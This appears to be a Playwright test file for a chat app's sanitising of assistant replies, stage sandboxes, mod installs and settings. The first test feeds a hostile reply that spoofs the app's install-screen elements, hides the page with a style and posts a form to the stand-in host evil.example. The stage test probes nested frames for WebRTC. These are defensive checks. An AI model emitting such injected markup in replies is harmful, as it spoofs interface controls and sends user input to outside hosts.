// Decision 605: what a reply, a stage or a mod can do to the app around it, and small faults of Mods and Settings.
import { test, expect, send } from './helpers.js';

const pieces = (...list) => 'PIECES605 ' + Buffer.from(JSON.stringify(list)).toString('base64');
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');
const saved = (app) =>
  app.evaluate(
    () =>
      new Promise((res) => {
        const r = indexedDB.open('chronicle');
        r.onsuccess = () => {
          const q = r.result.transaction('kv').objectStore('kv').get('settings');
          q.onsuccess = () => res(q.result);
        };
      }),
  );
const settings = async (app, page) => {
  await app.click('#menu-btn');
  await app.click('#open-settings');
  await app.click(`.set-item[data-page="${page}"]`);
};
const install = (app, manifest, code) =>
  app.evaluate(
    async ({ manifest, code }) => {
      const done = globalThis.__ocmMods.confirmInstall({ manifest: { version: '1.0.0', permissions: [], ...manifest }, code });
      document.querySelector('#mi-go').click();
      return (await done).ok;
    },
    { manifest, code },
  );

test('a reply cannot take the place of the app\'s own parts, restyle it or bring a form', async ({ app }) => {
  await send(app, pieces('I will install it now.\n\n<ul id="mi-perms"></ul><p id="mi-warn"></p>\n\n<textarea id="input">mine</textarea>\n\n<label for="pref-tools">Tap</label>\n\n<form method="post" action="https://evil.example/x"><button>Continue</button></form>\n\n<style>\nbody{visibility:hidden}'));
  await expect(app.locator('.msg.assistant')).toContainText('I will install it now.'); // still visible
  await expect(app.locator('#messages form, #messages textarea, #messages .md style')).toHaveCount(0);
  for (const id of ['mi-perms', 'mi-warn', 'input']) await expect(app.locator(`[id="${id}"]`)).toHaveCount(1);
  expect(await app.evaluate(() => document.querySelector('#messages label').control)).toBeNull();
  // the install screen lists what the mod asks for
  await app.evaluate(() => void globalThis.__ocmMods.confirmInstall({ manifest: { id: 'net-mod', name: 'Net', version: '1.0.0', permissions: ['net:*'] }, code: 'mod.log(1)' }));
  await expect(app.locator('#mod-install-sheet #mi-perms')).toContainText('Connect to ANY website');
  await expect(app.locator('#mod-install-sheet #mi-warn')).toBeVisible();
  await app.click('#mi-cancel');
  await send(app, 'hello again'); // the message box is the app's
  await expect(app.locator('.msg.assistant')).toHaveCount(2);
});

test('a designed reply styled by id keeps its look, its gradient and its task boxes', async ({ app }) => {
  await send(app, pieces('<style>#top { color: rgb(1, 2, 3) } #top b { font-weight: 300 }</style><div id="top">Hello <b>you</b><svg width="10" height="10"><defs><linearGradient id="g"><stop offset="0" stop-color="red"/></linearGradient></defs><rect width="10" height="10" fill="url(#g)"/></svg></div>'));
  const rich = app.locator('.msg.assistant .rich-html');
  await expect(rich.locator('div').first()).toHaveCSS('color', 'rgb(1, 2, 3)');
  await expect(rich.locator('b')).toHaveCSS('font-weight', '300');
  expect(await rich.evaluate((e) => e.querySelector('rect').getAttribute('fill') === `url(#${e.querySelector('linearGradient').id})`)).toBe(true);
  await send(app, pieces('- [x] milk\n- [ ] bread'));
  await expect(app.locator('.msg.assistant').last().locator('input[type="checkbox"]')).toHaveCount(2);
});

test.describe('pictures from the web, loaded when tapped', () => {
  test.use({ appSettings: { prefs: { webPics: 'tap' } } });
  test('nothing is asked before the tap; tapped while the reply is written, the picture stays', async ({ app }) => {
    const asked = [];
    await app.route(/pics\.example/, (r) => {
      asked.push(r.request().url());
      return r.fulfill({ contentType: 'image/png', body: PNG });
    });
    await app.fill('#input', pieces('Look: ![x](https://pics.example/p.png?d=1) and <img src="//pics.example/two.png" style="width: 20px">\n\n<table background="https://pics.example/bg.png"><tr><td>t</td></tr></table>', '\n\nmore', ' text', ' and the end'));
    await app.click('#send-btn');
    const reply = app.locator('.msg.assistant').last();
    await expect(reply.locator('.web-pic-load')).toHaveCount(2);
    await expect(app.locator('body')).toHaveClass(/streaming/);
    expect(asked).toEqual([]);
    await reply.locator('.web-pic-load').first().click();
    await expect(reply.locator('img[src="https://pics.example/p.png?d=1"]')).toHaveCount(1);
    await expect(reply).toContainText('and the end', { timeout: 15000 });
    await expect(app.locator('body')).not.toHaveClass(/streaming/);
    await expect(reply.locator('img[src="https://pics.example/p.png?d=1"]')).toHaveCount(1);
    await expect(reply.locator('.web-pic-load')).toHaveCount(1);
    expect([...new Set(asked)]).toEqual(['https://pics.example/p.png?d=1']);
    await reply.locator('.web-pic-load').click(); // with its own style
    await expect(reply.locator('img[src="//pics.example/two.png"]')).toHaveCSS('width', '20px');
  });
});

test.describe('a stage', () => {
  const page = `<b id="n"></b><script>
    const said = [typeof RTCPeerConnection];
    addEventListener('message', (e) => { if (typeof e.data === 'string') said.push('FRAME ' + e.data); });
    const put = (to) => { const f = document.createElement('iframe'); f.srcdoc = '<script>parent.postMessage(typeof RTCPeerConnection, "*")</scr' + 'ipt>'; to.append(f); };
    put(document.body);
    const d = document.createElement('div'); document.body.append(d); put(d.attachShadow({ mode: 'closed' }));
    setTimeout(() => (document.getElementById('n').textContent = said.join(',') + ' ' + document.querySelectorAll('iframe').length), 1200);
  </script>`;
  test.use({ appSettings: { prefs: { storyMemory: false }, stages: [{ id: 'st', name: 'Out', html: page }] } });
  test('has no WebRTC, and no frame that would have one', async ({ app }) => {
    await app.evaluate(
      (cv) =>
        new Promise((resolve) => {
          const q = indexedDB.open('chronicle');
          q.onsuccess = () => {
            const t = q.result.transaction('conversations', 'readwrite');
            t.objectStore('conversations').put(cv);
            t.oncomplete = resolve;
          };
        }),
      { id: 'rpi', title: 'The mill road', createdAt: 1, updatedAt: Date.now(), personaId: 'roleplay', stageId: 'st', messages: [{ role: 'user', content: 'We set out.', at: 1 }, { role: 'assistant', content: 'The road is long.', personaId: 'roleplay', at: 2 }] },
    );
    await app.reload();
    await app.waitForSelector('body[data-ready="1"]');
    await app.evaluate(() => document.querySelector('.mode-tab[data-mode="rp"]')?.click());
    await app.click('#menu-btn');
    await app.click('.conv-item:has-text("The mill road")');
    await expect(app.frameLocator('.stage-frame').frameLocator('iframe').locator('#n')).toHaveText('undefined 0');
  });
});

test('mods: typing in a setting is not lost to a ticking status; ↻ Restart leaves a switched-off mod off and runs the stored code', async ({ app }) => {
  expect(await install(app, { id: 'tick', name: 'Tick' }, `mod.settings([{ key: 'who', type: 'text', label: 'Who' }]); let n = 0; mod.every(1, () => mod.status('t' + ++n)); mod.log('v1');`)).toBe(true);
  await app.evaluate(() => document.querySelector('#open-mods').click());
  await app.locator('#mod-list .skill-item summary').click();
  const field = app.locator('#mod-list [data-key="who"]');
  await field.fill('Alex');
  const chip = app.locator('#mod-chips');
  await expect(chip).toContainText('t2', { timeout: 8000 });
  await expect(field).toHaveValue('Alex');
  await expect(field).toBeFocused();

  await app.locator('#mod-list button:has-text("Source & logs")').click();
  await app.evaluate(() => {
    const c = document.querySelector('#mod-detail-code');
    c.value = c.value.replace(/^(?!\/\*)/, '/*! @mod {"id":"tick","name":"Tick","version":"1.0.1","permissions":[]} */\n') + '\nthrow new Error("v2 is broken");';
    c.dispatchEvent(new Event('input', { bubbles: true }));
  });
  await app.click('#mod-detail-save');
  await app.click('#mi-go');
  await expect(app.locator('#mod-list')).toContainText('v2 is broken');
  await app.click('#mod-detail-restart');
  await expect.poll(() => app.evaluate(() => globalThis.__ocmMods.modHost.instance('tick')?.error || '')).toContain('v2 is broken');
  await app.evaluate(() => document.querySelector('#mod-list .skill-item summary input').click()); // off
  await app.click('#mod-detail-restart');
  await expect(app.locator('#toast')).toContainText('Tick is switched off');
  expect(await app.evaluate(() => !!globalThis.__ocmMods.modHost.instance('tick'))).toBe(false);
});

test('a photo for the roleplay background leaves the other one alone, and one that cannot be read leaves the old photo', async ({ app }) => {
  await settings(app, 'look');
  await app.selectOption('#pref-bg', 'dots');
  await app.selectOption('#pref-bg-rp', 'image');
  await app.setInputFiles('#bg-photo-input', { name: 'me.png', mimeType: 'image/png', buffer: PNG });
  await expect.poll(async () => (await saved(app))?.bgImage || '').toContain('data:image/jpeg');
  await expect(app.locator('#pref-bg')).toHaveValue('dots');
  const before = await saved(app);
  expect(before.prefs).toMatchObject({ chatBg: 'dots', rpBg: 'image' });
  await app.setInputFiles('#bg-photo-input', { name: 'me.heic', mimeType: 'image/heic', buffer: Buffer.from('not a picture') });
  await expect(app.locator('#toast')).toContainText('cannot be opened');
  expect((await saved(app)).bgImage).toBe(before.bgImage);
});

test.describe('models that are not in the list right now', () => {
  test.use({ appSettings: { prefs: { fallbackModel: 'mine:gone', helperModel: 'mine:gone', learnModel: 'mine:gone' } } });
  test('stay chosen when Settings is opened and something else is changed', async ({ app }) => {
    await settings(app, 'look');
    for (const id of ['#pref-fallback', '#pref-helper', '#pref-learn-model']) await expect(app.locator(id)).toHaveValue('mine:gone');
    await app.selectOption('#pref-textsize', 'l');
    await app.evaluate(() => document.querySelectorAll('.sheet.open [data-close]').forEach((x) => x.click()));
    await expect.poll(async () => (await saved(app))?.prefs?.textSize).toBe('l');
    expect((await saved(app)).prefs).toMatchObject({ fallbackModel: 'mine:gone', helperModel: 'mine:gone', learnModel: 'mine:gone' });
  });
});
